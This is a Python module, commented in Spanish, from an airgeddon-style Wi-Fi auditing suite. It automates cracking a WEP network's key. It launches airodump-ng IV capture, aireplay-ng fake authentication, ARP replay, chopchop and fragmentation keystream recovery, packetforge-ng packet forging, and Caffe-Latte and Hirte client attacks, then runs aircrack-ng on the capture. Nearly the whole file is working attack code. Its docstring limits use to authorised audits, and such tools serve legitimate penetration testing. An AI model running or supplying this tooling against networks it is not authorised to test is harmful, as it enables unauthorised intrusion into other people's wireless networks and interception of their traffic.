#!/usr/bin/env python3
"""Suite WEP guiada: captura de IVs + varias tecnicas de inyeccion + crack.

Agrupa, estilo airgeddon, las tecnicas clasicas bajo un unico flujo:

- ARP replay (con fake auth): acelera IVs reinyectando un ARP capturado.
- ChopChop y Fragmentation: recuperan keystream (PRGA) para forjar un ARP con
  packetforge-ng cuando no hay trafico ARP que capturar.
- Caffe-Latte y Hirte: ataques "clientless" contra un cliente aislado del AP.

Todas comparten la misma captura de IVs (airodump-ng) y el mismo crack final
(aircrack-ng). Uso exclusivo en auditorias autorizadas sobre redes propias o
con permiso explicito.
"""

import os
import time

from utilitis.activeDisable import loadMonitorIface
from utilitis.terminal import launchInTerminal
from utilitis.common import (
    RED, GREEN, YELLOW, GRAY, RESET,
    capturesPath, requireTools, setChannel, shQuote,
    isValidBssid, isValidChannel, isValidIface,
)
from config.logEvent import logEvent


def _ifaceMac(iface):
    """Lee la MAC actual de la interfaz desde sysfs, o None si no se puede."""
    try:
        return open(f"/sys/class/net/{iface}/address").read().strip()
    except Exception:
        return None


def _startIvCapture(iface, bssid, ch, outBase):
    # 1. Captura de IVs
    dumpProc = launchInTerminal(
        "WEP: captura de IVs",
        f"airodump-ng --bssid {bssid} --channel {ch} --write {shQuote(str(outBase))} {iface}",
        keepOpen=True,
    )
    time.sleep(2)
    return dumpProc


def _fakeAuth(iface, bssid):
    # 2. Autenticacion falsa con el AP
    launchInTerminal(
        "WEP: fake auth",
        f"aireplay-ng --fakeauth 30 -a {bssid} {iface}",
        keepOpen=True,
    )
    time.sleep(1)


def _arpReplay(iface, bssid):
    # 3. Inyeccion ARP para acelerar la generacion de IVs
    launchInTerminal(
        "WEP: ARP replay",
        f"aireplay-ng --arpreplay -b {bssid} {iface}",
        keepOpen=True,
    )


def _keystreamAttack(iface, bssid, mode, outDir):
    """Lanza chopchop (-4) o fragmentation (-5) para recuperar PRGA (.xor).

    Args:
        iface: Interfaz en modo monitor.
        bssid: BSSID del AP objetivo.
        mode: "chopchop" o "fragment".
        outDir: Directorio donde se escribiran los ficheros .xor.
    """
    ourMac = _ifaceMac(iface)
    hopt = f"-h {ourMac} " if ourMac else ""
    flag = "-4" if mode == "chopchop" else "-5"
    title = "WEP: chopchop" if mode == "chopchop" else "WEP: fragmentation"
    # Ejecutamos dentro de outDir para que el .xor quede junto a las capturas.
    launchInTerminal(
        title,
        f"cd {shQuote(str(outDir))} && aireplay-ng {flag} -b {bssid} {hopt}{iface}",
        keepOpen=True,
    )
    print(f"\n{GRAY}[*] Acepta el paquete en la ventana ({title}). Generara un .xor con el keystream.{RESET}")


def _forgeAndInject(iface, bssid, outDir):
    """Forja un ARP con packetforge-ng desde un .xor y lo reinyecta (-2)."""
    if not requireTools("packetforge-ng"):
        return
    xorFiles = sorted(outDir.glob("*.xor"))
    if not xorFiles:
        print(f"{YELLOW}[!] No hay ficheros .xor en {outDir}. Ejecuta antes chopchop/fragmentation.{RESET}")
        return
    print(f"\n{GRAY}Keystreams (.xor) disponibles:{RESET}")
    for i, x in enumerate(xorFiles, 1):
        print(f"  {i}. {x.name}")
    print("  0. Cancelar")
    sel = input("Elige el .xor: ").strip()
    if sel == "0" or not sel.isdigit() or not (1 <= int(sel) <= len(xorFiles)):
        return
    xor = xorFiles[int(sel) - 1]

    ourMac = _ifaceMac(iface)
    hopt = f"-h {ourMac} " if ourMac else ""
    arpPacket = outDir / "wep_arp_forged.cap"
    # Forjamos un ARP broadcast valido con el keystream recuperado.
    launchInTerminal(
        "WEP: packetforge-ng",
        f"packetforge-ng -0 -a {bssid} {hopt}-k 255.255.255.255 "
        f"-l 255.255.255.255 -y {shQuote(str(xor))} -w {shQuote(str(arpPacket))}",
        keepOpen=True,
    )
    time.sleep(1)
    # Reinyectamos el ARP forjado para generar IVs rapidamente.
    launchInTerminal(
        "WEP: inyeccion ARP forjado",
        f"aireplay-ng -2 -r {shQuote(str(arpPacket))} {iface}",
        keepOpen=True,
    )
    print(f"{GREEN}[+] Inyectando ARP forjado. Observa subir #Data en la captura de IVs.{RESET}")


def _clientlessAttack(iface, bssid, mode):
    """Caffe-Latte (-L) o Hirte (-N): atacan a un cliente aislado del AP."""
    flag = "-L" if mode == "caffe" else "-N"
    title = "WEP: caffe-latte" if mode == "caffe" else "WEP: hirte"
    launchInTerminal(
        title,
        f"aireplay-ng {flag} -b {bssid} {iface}",
        keepOpen=True,
    )
    print(f"\n{GRAY}[*] {title}: requiere un cliente WEP cercano que intente asociarse.{RESET}")


def _crackWep(bssid, capFile):
    print(f"{YELLOW}[*] Crackeando con aircrack-ng...{RESET}")
    launchInTerminal(
        "WEP: aircrack-ng",
        f"aircrack-ng -b {bssid} {shQuote(str(capFile))}",
        keepOpen=True,
    )
    print(f"{GREEN}[+] aircrack-ng lanzado sobre {capFile}.{RESET}")


def attackWEP(target):
    """Flujo WEP guiado: captura IVs y ofrece varias tecnicas de inyeccion.

    Comparte la captura de IVs y el crack final entre todas las tecnicas. Cada
    tecnica se lanza en su propia ventana; el usuario deja subir el #Data y
    luego crackea.

    Args:
        target: Red objetivo seleccionada (dict con bssid, ch, essid).
    """
    if not requireTools("airodump-ng", "aireplay-ng", "aircrack-ng"):
        return
    if not target:
        print(f"{RED}[!] No hay red seleccionada.{RESET}")
        return
    iface = loadMonitorIface()
    if not iface:
        print(f"{RED}[!] No hay interfaz en modo monitor.{RESET}")
        return

    bssid = target["bssid"]
    ch = target["ch"]
    essid = target["essid"]
    # Validamos antes de interpolar en comandos que se ejecutan como root.
    if not isValidIface(iface):
        print(f"{RED}[!] Nombre de interfaz no valido: {iface}{RESET}")
        return
    if not isValidBssid(bssid):
        print(f"{RED}[!] BSSID no valido: {bssid}{RESET}")
        return
    if not isValidChannel(ch):
        print(f"{RED}[!] Canal no valido: {ch}{RESET}")
        return
    setChannel(iface, ch)

    outDir = capturesPath()
    safe = bssid.replace(":", "")
    outBase = outDir / f"wep_{safe}"
    for f in outDir.glob(f"wep_{safe}*"):
        try:
            os.remove(f)
        except Exception:
            pass

    print(f"\n{YELLOW}[*] Suite WEP contra {essid} ({bssid}) canal {ch}.{RESET}")
    print("\nTecnica de inyeccion:")
    print("1. ARP replay + fake auth (clasico, requiere trafico ARP)")
    print("2. ChopChop (recupera keystream sin ARP)")
    print("3. Fragmentation (recupera keystream sin ARP)")
    print("4. Forjar ARP desde keystream e inyectar (tras chopchop/fragment)")
    print("5. Caffe-Latte (cliente aislado)")
    print("6. Hirte (cliente aislado)")
    print("0. Cancelar")
    tech = input("Elige [1]: ").strip() or "1"
    if tech == "0":
        return

    # Captura de IVs compartida por todas las tecnicas.
    dumpProc = _startIvCapture(iface, bssid, ch, outBase)
    if not dumpProc:
        return

    if tech == "1":
        _fakeAuth(iface, bssid)
        _arpReplay(iface, bssid)
    elif tech == "2":
        _fakeAuth(iface, bssid)
        _keystreamAttack(iface, bssid, "chopchop", outDir)
    elif tech == "3":
        _fakeAuth(iface, bssid)
        _keystreamAttack(iface, bssid, "fragment", outDir)
    elif tech == "4":
        _forgeAndInject(iface, bssid, outDir)
    elif tech == "5":
        _clientlessAttack(iface, bssid, "caffe")
    elif tech == "6":
        _clientlessAttack(iface, bssid, "hirte")
    else:
        print(f"{RED}[!] Tecnica no valida.{RESET}")
        return

    logEvent(f"Ataque WEP (tecnica {tech}) iniciado contra {bssid}")
    print(f"\n{GRAY}[*] Deja subir el #Data en airodump (idealmente >20000 IVs).{RESET}")
    input("Pulsa ENTER para intentar el crack...")

    capFile = f"{outBase}-01.cap"
    if not os.path.exists(capFile):
        print(f"{RED}[!] No se genero la captura.{RESET}")
        return

    _crackWep(bssid, capFile)
    input("\nENTER para volver al menu (deten las ventanas al terminar)...")
